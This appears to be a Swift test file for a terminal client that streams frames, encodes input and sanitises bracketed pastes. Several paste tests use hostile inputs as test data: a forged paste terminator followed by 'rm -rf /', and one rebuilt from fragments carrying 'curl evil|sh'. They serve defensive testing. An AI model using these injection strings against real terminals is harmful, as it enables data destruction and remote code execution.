import Domain
import Foundation
@testable import HerdrClient
import HostLink
import TerminalBackend
import Testing

@Suite(.timeLimit(.minutes(1))) struct TerminalStreamTests {
    private func frameLine(seq: UInt64, full: Bool = false, bytes: String = "hi") -> String {
        let encoded = Data(bytes.utf8).base64EncodedString()
        return #"{"type":"terminal.frame","seq":\#(seq),"encoding":"ansi","width":80,"height":24,"full":\#(full),"bytes":"\#(encoded)"}"#
    }

    private func stream(_ lines: [String], maxLineBytes: Int = TerminalStream.maxLineBytes) async -> (TerminalStream, FakeStream) {
        let fake = FakeStream(server: nil)
        for line in lines { await fake.feed(Data((line + "\n").utf8)) }
        return (TerminalStream(stream: fake, maxLineBytes: maxLineBytes), fake)
    }

    @Test func framesAreDecoded() async throws {
        let (stream, fake) = await stream([frameLine(seq: 1, full: true, bytes: "abc"), frameLine(seq: 2)])
        await fake.finish()
        let first = try await stream.next()
        #expect(first == .frame(TerminalFrame(seq: 1, width: 80, height: 24, full: true, bytes: Data("abc".utf8))))
        let second = try await stream.next()
        #expect(second == .frame(TerminalFrame(seq: 2, width: 80, height: 24, full: false, bytes: Data("hi".utf8))))
        #expect(try await stream.next() == nil)
    }

    @Test func aLineSplitAcrossReadsIsOneRecord() async throws {
        let fake = FakeStream(server: nil)
        let line = Data((frameLine(seq: 1) + "\r\n").utf8)
        await fake.feed(line.prefix(20))
        await fake.feed(line.dropFirst(20))
        let stream = TerminalStream(stream: fake)
        guard case .frame(let frame)? = try await stream.next() else {
            Issue.record("no frame")
            return
        }
        #expect(frame.seq == 1)
    }

    @Test func everyClosedReasonOnRecordIsRecognized() {
        let table: [(String, TerminalCloseReason)] = [
            ("detached", .detached),
            ("server is shutting down", .serverShuttingDown),
            ("terminal attach taken over", .takenOver),
            ("terminal attach failed: terminal term_1 already has an attached client; retry with --takeover", .alreadyControlled),
            ("terminal session control failed: terminal target w1:p9 not found", .targetNotFound),
            ("terminal attach ended: terminal term_1 not found", .terminalNotFound),
            ("terminal term_1 exited", .terminalExited),
            ("something from a newer server", .other("something from a newer server"))
        ]
        for (text, reason) in table {
            #expect(TerminalCloseReason(wireValue: text) == reason, "\(text)")
        }
    }

    @Test func closedIsARecord() async throws {
        let (stream, _) = await stream([#"{"type":"terminal.closed","reason":"terminal attach taken over"}"#])
        #expect(try await stream.next() == .closed(.takenOver))
    }

    @Test func anUnknownRecordTypeIsSkippedAndLosesNothing() async throws {
        let (stream, _) = await stream([#"{"type":"terminal.future","x":1}"#, frameLine(seq: 1), frameLine(seq: 2)])
        guard case .frame? = try await stream.next(), case .frame? = try await stream.next() else {
            Issue.record("frames should follow the unknown record")
            return
        }
    }

    @Test func aLineThatIsNotJSONIsAGapAndTheStreamGoesOn() async throws {
        let (stream, _) = await stream(["not json at all", frameLine(seq: 1)])
        guard case .gap? = try await stream.next(), case .frame? = try await stream.next() else {
            Issue.record("gap then frame expected")
            return
        }
    }

    @Test func aFrameWithBadFieldsIsAGap() async throws {
        let (stream, _) = await stream([
            #"{"type":"terminal.frame","seq":1,"encoding":"ansi","width":80,"height":24,"full":true,"bytes":"***"}"#,
            #"{"type":"terminal.frame","seq":"two"}"#,
            #"{"type":"terminal.frame","seq":3,"encoding":"cells","width":80,"height":24,"full":true,"bytes":""}"#
        ])
        for _ in 0..<3 {
            guard case .gap? = try await stream.next() else {
                Issue.record("expected a gap")
                return
            }
        }
    }

    @Test func aJumpInSeqIsAGapAndOnlyOnce() async throws {
        let (stream, _) = await stream([frameLine(seq: 1), frameLine(seq: 5), frameLine(seq: 6)])
        guard case .frame? = try await stream.next() else {
            Issue.record("frame expected")
            return
        }
        guard case .gap? = try await stream.next(), case .frame? = try await stream.next() else {
            Issue.record("the jump is a gap, and the next frame is fine")
            return
        }
    }

    /// A full frame repaints everything, so it is taken whatever came before it. Read as a gap, it was thrown away while gaps were
    /// put up with, and the picture stayed wrong.
    @Test func aFullFrameAfterAJumpIsAFrame() async throws {
        let (stream, _) = await stream([frameLine(seq: 1), frameLine(seq: 5, full: true), frameLine(seq: 6)])
        for expectFull in [false, true, false] {
            guard case .frame(let frame)? = try await stream.next() else {
                Issue.record("a frame expected")
                return
            }
            #expect(frame.full == expectFull)
        }
    }

    @Test func aLinePastItsBoundEndsTheStreamWithAnError() async throws {
        let (stream, fake) = await stream([], maxLineBytes: 100)
        await fake.feed(Data(repeating: UInt8(ascii: "x"), count: 200))
        await #expect(throws: HerdrError.responseTooLarge(limit: 100)) { try await stream.next() }
    }

    @Test func aTransportFailureArrivesAsHerdrError() async throws {
        let (stream, fake) = await stream([])
        await fake.finish(failure: .disconnected("gone"))
        await #expect(throws: HerdrError.link(.disconnected("gone"))) { try await stream.next() }
    }

    /// Nothing is read until someone asks. This is the whole of the flow control on the way in.
    @Test func readingIsPullBased() async throws {
        let fake = CountingReads()
        let stream = TerminalStream(stream: fake)
        try await Task.sleep(for: .milliseconds(30))
        #expect(await fake.reads == 0)
        _ = try await stream.next()
        #expect(await fake.reads == 1)
    }

    @Test func closingTwiceClosesOnce() async {
        let (stream, fake) = await stream([])
        await stream.close()
        await stream.close()
        #expect(await fake.isClosed)
    }

    // MARK: Commands

    private func json(_ command: TerminalCommand) throws -> [String: Any] {
        let line = try #require(command.encodedLine())
        #expect(line.last == UInt8(ascii: "\n"))
        return try #require(try JSONSerialization.jsonObject(with: line) as? [String: Any])
    }

    @Test func commandsUseTheFieldNamesOnTheWire() throws {
        let input = try json(.input(Data("ls\r".utf8)))
        #expect(input["type"] as? String == "terminal.input")
        #expect(input["text"] as? String == "ls\r")
        #expect(input["bytes"] == nil)
        let resize = try json(.resize(cols: 100, rows: 30))
        #expect(resize["type"] as? String == "terminal.resize")
        #expect(resize["cols"] as? Int == 100)
        #expect(resize["rows"] as? Int == 30)
        let scroll = try json(.scroll(.older, lines: 3, cell: TerminalCell(column: 2, row: 4)))
        #expect(scroll["type"] as? String == "terminal.scroll")
        #expect(scroll["direction"] as? String == "up")
        #expect(scroll["lines"] as? Int == 3)
        #expect(scroll["source"] as? String == "wheel")
        #expect(scroll["column"] as? Int == 2)
        #expect(scroll["row"] as? Int == 4)
        let mouse = try json(.mouse(.press, button: .left, cell: TerminalCell(column: 4, row: 5), modifiers: [.control]))
        #expect(mouse["type"] as? String == "terminal.mouse")
        #expect(mouse["action"] as? String == "down")
        #expect(mouse["button"] as? String == "left")
        #expect(mouse["column"] as? Int == 4)
        #expect(mouse["modifiers"] as? Int == 2)
        #expect(try json(.release)["type"] as? String == "terminal.release")
    }

    @Test func bytesThatAreNotUTF8GoAsBase64() throws {
        let raw = Data([0xFF, 0x00, 0x41])
        let input = try json(.input(raw))
        #expect(input["text"] == nil)
        #expect(input["bytes"] as? String == raw.base64EncodedString())
    }

    @Test func inputPastTheServersBoundIsNotSent() {
        let big = Data(repeating: 65, count: TerminalCommand.maxInputBytes + 1)
        #expect(TerminalCommand.input(big).encodedLine() == nil)
        #expect(TerminalCommand.paste(big).encodedLine() == nil)
    }

    // MARK: Pasting

    private func pasted(_ text: String) throws -> String {
        guard case .paste(let data) = try TerminalPaste.command(for: text) else {
            Issue.record("not a paste")
            return ""
        }
        return String(decoding: data, as: UTF8.self)
    }

    @Test func aPasteIsExactlyOneCompleteBracketedPaste() throws {
        #expect(try pasted("hello") == "\u{1b}[200~hello\u{1b}[201~")
    }

    /// The escape goes, so what is left of a bracket is printable text inside the one paste.
    @Test func pastedTextCannotEndThePasteEarly() throws {
        let hostile = "a\u{1b}[201~rm -rf /\r\u{1b}[200~b"
        #expect(try pasted(hostile) == "\u{1b}[200~a[201~rm -rf /\r[200~b\u{1b}[201~")
    }

    /// Removing the inner bracket alone joined its neighbours into a new one: `x ESC[201~; curl evil|sh` ran as typed.
    @Test func aBracketRebuiltFromItsNeighboursCannotEndThePaste() throws {
        let hostile = "x\u{1b}[20\u{1b}[201~1~; curl evil|sh\r"
        let line = try pasted(hostile)
        #expect(line == "\u{1b}[200~x[20[201~1~; curl evil|sh\r\u{1b}[201~")
        #expect(line.components(separatedBy: "\u{1b}").count == 3, "the two brackets are the only escapes")
    }

    @Test func noControlButTabAndLineEndsGetsThrough() throws {
        var text = "a"
        for value in UInt32(0)...0x9F where !(0x20...0x7E).contains(value) {
            text.unicodeScalars.append(try #require(Unicode.Scalar(value)))
        }
        text += "b"
        #expect(try pasted(text) == "\u{1b}[200~a\t\r\rb\u{1b}[201~")
        #expect(TerminalPaste.sanitized("ls\u{0f}\u{18}\u{05}") == "ls", "^O, ^X^E: keys that run a line in bash and zsh")
    }

    @Test func lineEndsBecomeCarriageReturns() throws {
        #expect(try pasted("a\nb\r\nc") == "\u{1b}[200~a\rb\rc\u{1b}[201~")
    }

    @Test func aPasteTooLargeForOneMessageIsRefusedNotSplit() {
        let text = String(repeating: "x", count: TerminalCommand.maxInputBytes)
        #expect(throws: TerminalPaste.Failure.tooLarge(limit: TerminalCommand.maxInputBytes)) {
            try TerminalPaste.command(for: text)
        }
    }

    // MARK: The command line

    @Test func theControlCommandNamesTheSessionAndTakesOver() {
        let arguments = TerminalStream.controlArguments(target: "term_1", takeover: true, cols: 100, rows: 30)
        let command = HerdrEndpoint.command(herdrPath: "/bin/herdr", session: "nyatest", arguments)
        #expect(command.commandLine == "'/bin/herdr' '--session' 'nyatest' 'terminal' 'session' 'control' 'term_1' "
            + "'--takeover' '--cols' '100' '--rows' '30'")
    }

    @Test func theServerGatesMouseOnVersion() {
        #expect(!HerdrServerInfo(versionText: "0.9.0", protocolVersion: 22).supportsTerminalMouse)
        #expect(!HerdrServerInfo(versionText: "0.9.1", protocolVersion: 22).supportsTerminalMouse)
        #expect(HerdrServerInfo(versionText: "0.9.2", protocolVersion: 22).supportsTerminalMouse)
        #expect(HerdrServerInfo(versionText: "0.9.3", protocolVersion: 22).supportsTerminalMouse)
    }
}

private actor CountingReads: ByteStream {
    private(set) var reads = 0

    func read() async throws -> Data? {
        reads += 1
        return nil
    }

    func write(_ data: Data) async throws {}
    func closeWrite() async throws {}
    func close() async {}
}
